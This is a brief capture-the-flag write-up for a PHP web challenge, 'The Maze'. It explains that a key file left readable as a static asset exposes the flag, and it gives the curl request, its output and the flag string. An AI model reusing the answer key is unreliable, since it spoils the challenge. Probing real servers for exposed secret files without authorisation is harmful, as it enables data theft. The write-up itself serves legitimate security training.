# The Maze (MCTF)

- **Category:** Web
- **Target:** `http://10.240.13.70:8000`
- **Flag:** `MCTF26{M4Z3_D3_R4ND0M}`

## Summary

The challenge provides a PHP "infinite maze" source blueprint (`maze_layout.tar.gz`). Reviewing the source shows a seeded page generator backed by `assets/movie_scripts/noobai.db` and a key file at `assets/movie_scripts/mctfkey.txt`. On the live deployment, the key file is directly accessible as a static asset.

## Key source observations

- `Dockerfile`: PHP built-in server on port 8000, app in `/app/nb_task1`.
- `router.php`: routes `/` to index; `.txt`/`.css`/trailing `/`/other paths to controllers that deterministically generate maze content from URI-seeded RNG.
- `assets/movie_scripts/mctfkey.txt`: contains flag (redacted in blueprint, real on live target).

## Exploit

```bash
curl -sS http://10.240.13.70:8000/assets/movie_scripts/mctfkey.txt
```

Output:

```text
MCTF MCTF26{M4Z3_D3_R4ND0M} MCTF
```

## Flag

`MCTF26{M4Z3_D3_R4ND0M}`